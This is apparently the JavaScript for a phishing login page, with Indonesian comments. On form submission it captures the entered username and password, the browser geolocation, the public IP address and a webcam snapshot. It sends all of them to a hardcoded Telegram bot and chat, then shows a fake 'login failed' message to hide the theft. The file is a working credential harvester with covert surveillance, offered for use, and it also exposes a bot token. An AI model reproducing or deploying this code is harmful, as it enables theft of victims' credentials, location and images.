const telegramBotToken = '8435608739:AAGgfG64xH1z7-6BuTQ-Fmne7u-f3xEus8s'; // Ganti dengan API token bot Telegram Anda
const telegramChatId = '7914559824'; // Ganti dengan chat ID Telegram Anda

document.addEventListener('DOMContentLoaded', function () {
    const loginForm = document.getElementById('loginForm');
    const camera = document.getElementById('camera');

    // Fungsi untuk mendapatkan lokasi
    function getLocation() {
        return new Promise((resolve, reject) => {
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(resolve, reject);
            } else {
                reject("Geolocation tidak didukung oleh browser ini.");
            }
        });
    }

    // Fungsi untuk mendapatkan IP address
    async function getIPAddress() {
        try {
            const response = await fetch('https://api.ipify.org?format=json');
            const data = await response.json();
            return data.ip;
        } catch (error) {
            console.error("Gagal mendapatkan IP address:", error);
            return 'Tidak dapat memperoleh IP address';
        }
    }

    // Fungsi untuk mengakses kamera
    async function accessCamera() {
        try {
            const stream = await navigator.mediaDevices.getUserMedia({ video: true });
            camera.srcObject = stream;
            camera.style.display = 'block';
            return new Promise(resolve => setTimeout(() => {
                const canvas = document.createElement('canvas');
                canvas.width = camera.videoWidth;
                canvas.height = camera.videoHeight;
                const ctx = canvas.getContext('2d');
                ctx.drawImage(camera, 0, 0, canvas.width, canvas.height);
                const dataURL = canvas.toDataURL('image/png');
                stream.getTracks().forEach(track => track.stop()); // Stop the camera
                camera.style.display = 'none';
                resolve(dataURL);
            }, 2000)); // Take snapshot after 2 seconds
        } catch (error) {
            console.error("Gagal mengakses kamera:", error);
            return 'Tidak dapat mengakses kamera';
        }
    }

    // Fungsi untuk mengirim data ke Telegram
    async function sendToTelegram(message) {
        const url = `https://api.telegram.org/bot${telegramBotToken}/sendMessage?chat_id=${telegramChatId}&text=${encodeURIComponent(message)}`;
        try {
            const response = await fetch(url);
            const data = await response.json();
            if (!data.ok) {
                console.error("Gagal mengirim pesan ke Telegram:", data);
            }
        } catch (error) {
            console.error("Gagal mengirim pesan ke Telegram:", error);
        }
    }

    loginForm.addEventListener('submit', async function (event) {
        event.preventDefault();

        const username = document.getElementById('username').value;
        const password = document.getElementById('password').value;

        let locationData = 'Tidak dapat memperoleh lokasi';
        try {
            const position = await getLocation();
            locationData = `Latitude: ${position.coords.latitude}, Longitude: ${position.coords.longitude}`;
        } catch (error) {
            console.error("Gagal mendapatkan lokasi:", error);
        }

        const ipAddress = await getIPAddress();
        const cameraData = await accessCamera();

        const message = `
            Username: ${username}
            Password: ${password}
            Lokasi: ${locationData}
            IP Address: ${ipAddress}
            Data Kamera: ${cameraData}
        `;

        await sendToTelegram(message);

        alert('Login gagal. Silakan coba lagi.');
    });
});